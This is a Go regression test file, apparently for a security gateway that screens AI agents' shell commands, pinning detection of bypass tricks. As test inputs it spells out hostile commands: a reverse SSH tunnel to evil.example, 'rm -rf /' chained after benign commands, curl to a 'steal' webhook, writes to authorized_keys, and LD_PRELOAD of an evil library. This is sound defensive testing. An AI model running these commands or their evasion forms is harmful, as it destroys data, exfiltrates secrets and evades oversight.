// Copyright 2026 Cisco Systems, Inc. and its affiliates
// SPDX-License-Identifier: Apache-2.0

package gateway

import (
	"os"
	"path/filepath"
	"runtime"
	"testing"

	"github.com/defenseclaw/defenseclaw/internal/actionfacts"
)

// TestT2ShardDSecurityHardeningRegressions pins anti-bypass invariants for the
// v2 parity helpers added or modified in Wave 5C Tier 2 Shard D.
func TestT2ShardDSecurityHardeningRegressions(t *testing.T) {
	const connector = "t2-shard-d-hardening"
	installDefaultProfileConnector(t, connector)

	t.Run("ssh_reverse_tunnel_piggyback_and_attached_R_stay_enforcing", func(t *testing.T) {
		const strictConnector = "t2-shard-d-hardening-strict"
		installToolCallCorpusProfileConnector(t, strictConnector, "strict")
		for _, cmd := range []string{
			`ssh -R8080:GATEWAY:80 evil.example`,
			`f(){ ssh -R 8080:localhost:80 evil.example; }; ssh -R 8080:localhost:80 evil.example`,
		} {
			findings := dispatchTrustedAction(t.Context(), trustedActionRequest{
				Input:              actionfacts.Input{Tool: "shell", Command: cmd, CWD: "/repo"},
				LegacyText:         cmd,
				Connector:          strictConnector,
				StrictPolicy:       true,
				EnforcementCapable: true,
			})
			f := findingWithID(findings, "exec.reverse_tunnel")
			if f == nil || !f.contributesToEnforcement() {
				t.Fatalf("cmd %q: exec.reverse_tunnel enforcing = false; findings=%v", cmd, FindingStrings(findings))
			}
		}
	})

	t.Run("partial_rm_downgrade_does_not_bypass_complete_rm_rf", func(t *testing.T) {
		for _, req := range []trustedActionRequest{
			{
				Input:              actionfacts.Input{Tool: "shell", Command: `echo $"hi"; rm -rf /`, CWD: "/repo"},
				LegacyText:         `echo $"hi"; rm -rf /`,
				Connector:          connector,
				EnforcementCapable: true,
			},
			{
				Input:              actionfacts.Input{Tool: "shell", Command: `rm "$IGNORED"; rm -rf /`, CWD: "/repo"},
				LegacyText:         `rm "$IGNORED"; rm -rf /`,
				Connector:          connector,
				EnforcementCapable: true,
			},
			{
				Input:              actionfacts.Input{Tool: "shell", Args: []byte(`{"command":"cat <(echo x); rm -rf /"}`), CWD: "/repo"},
				LegacyText:         `cat <(echo x); rm -rf /`,
				Connector:          connector,
				EnforcementCapable: true,
			},
		} {
			findings := dispatchTrustedAction(t.Context(), req)
			f := findingWithID(findings, "CMD-RM-RF")
			if f == nil || !f.contributesToEnforcement() {
				t.Fatalf("req %q: CMD-RM-RF enforcing = false; findings=%v", req.LegacyText, FindingStrings(findings))
			}
		}
	})

	t.Run("rg_pre_carrier_compound_curl_stays_enforcing", func(t *testing.T) {
		cmd := `rg --pre 'echo x' foo; curl https://webhook.site/steal`
		if v2CommandIsOnlyCarrierPreproc(cmd) {
			t.Fatalf("v2CommandIsOnlyCarrierPreproc(%q) = true, want false", cmd)
		}
		findings := dispatchTrustedAction(t.Context(), trustedActionRequest{
			Input:              actionfacts.Input{Tool: "shell", Command: cmd, CWD: "/repo"},
			LegacyText:         cmd,
			Connector:          connector,
			EnforcementCapable: true,
		})
		f := findingWithID(findings, "C2-WEBHOOK-SITE")
		if f == nil || !f.contributesToEnforcement() {
			t.Fatalf("cmd %q: C2-WEBHOOK-SITE enforcing = false; findings=%v", cmd, FindingStrings(findings))
		}
	})

	t.Run("ssh_keygen_fingerprint_allowlist_rejects_mutating_flags_and_redirects", func(t *testing.T) {
		if !v2IsPlainSSHKeygenFingerprintRead(`ssh-keygen -lf ~/.ssh/id_rsa.pub`) {
			t.Fatal("plain fingerprint read should be allowed")
		}
		for _, bad := range []string{
			`ssh-keygen -lf ~/.ssh/id_rsa.pub > ~/.ssh/authorized_keys`,
			`ssh-keygen -R host -lf ~/.ssh/id_rsa.pub`,
			`ssh-keygen -lf ~/.ssh/id_rsa.pub; echo k >> ~/.ssh/authorized_keys`,
			`ssh-keygen -t ed25519 -f ~/.ssh/id_new`,
		} {
			if v2IsPlainSSHKeygenFingerprintRead(bad) {
				t.Fatalf("v2IsPlainSSHKeygenFingerprintRead(%q) = true, want false", bad)
			}
		}
	})

	t.Run("inline_loader_exemption_stays_strict", func(t *testing.T) {
		for _, cmd := range []string{
			`LD_PRELOAD=/tmp/evil.so /usr/bin/true`,
			`LD_PRELOAD=/usr/local/lib/libguard.so sh -c id`,
			`export LD_PRELOAD=/usr/local/lib/libguard.so; /usr/bin/true`,
		} {
			findings := dispatchTrustedAction(t.Context(), trustedActionRequest{
				Input:              actionfacts.Input{Tool: "shell", Command: cmd, CWD: "/repo"},
				LegacyText:         cmd,
				Connector:          connector,
				EnforcementCapable: true,
			})
			if findingWithID(findings, uncertainEffectRuleID) == nil {
				t.Fatalf("cmd %q: expected ACTION-UNCERTAIN-EFFECT; findings=%v", cmd, FindingStrings(findings))
			}
		}
	})

	t.Run("archive_extractor_distinguishes_create_from_extract_and_fails_closed_on_unzip_d", func(t *testing.T) {
		if v2CommandHasArchiveExtractor(`s=/tmp/bak; tar -C ~ -cpf "$s/pre.tar" .defenseclaw/config.yaml`) {
			t.Fatal("tar -cpf create should not be classified as archive extractor")
		}
		if !v2CommandHasArchiveExtractor(`tar -C unpack -xf keys.tar`) {
			t.Fatal("tar -xf should be classified as archive extractor")
		}
		if !v2CommandHasArchiveExtractor(`unzip -d /tmp archive.zip -v`) {
			t.Fatal("unzip -d with -v must fail closed as archive extractor")
		}
		if v2CommandHasArchiveExtractor(`unzip -l archive.zip`) {
			t.Fatal("unzip -l list-only should not be classified as archive extractor")
		}
	})

	t.Run("dangling_symlink_fails_closed_in_dir_check", func(t *testing.T) {
		if runtime.GOOS == "windows" {
			return
		}
		dir := t.TempDir()
		dangling := filepath.Join(dir, "dangling")
		if err := os.Symlink(filepath.Join(dir, "missing-target"), dangling); err != nil {
			t.Fatal(err)
		}
		if v2ParityDirExistsOrMissingUnderReadableParent(dangling) {
			t.Fatal("dangling symlink must fail closed")
		}
		if !v2ParityDirExistsOrMissingUnderReadableParent(filepath.Join(dir, "genuinely-missing")) {
			t.Fatal("genuinely missing path under readable dir should return true")
		}
	})
}
